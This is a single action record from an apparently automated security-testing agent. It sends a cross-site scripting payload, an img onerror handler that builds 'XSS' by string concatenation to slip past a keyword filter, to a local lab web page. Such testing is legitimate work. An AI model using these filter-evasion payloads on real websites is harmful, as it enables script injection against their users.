# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if 'XSS' substring is removed or if single quotes are filtered; if onerror survives and string concat produces XSS then filter is XSS-string-based only","directly_call_identifier":"test_img_onerror_with_string_concat","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\"\u003e\u003cimg src=x onerror=alert('XS'+'S')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32823/page"}}
```

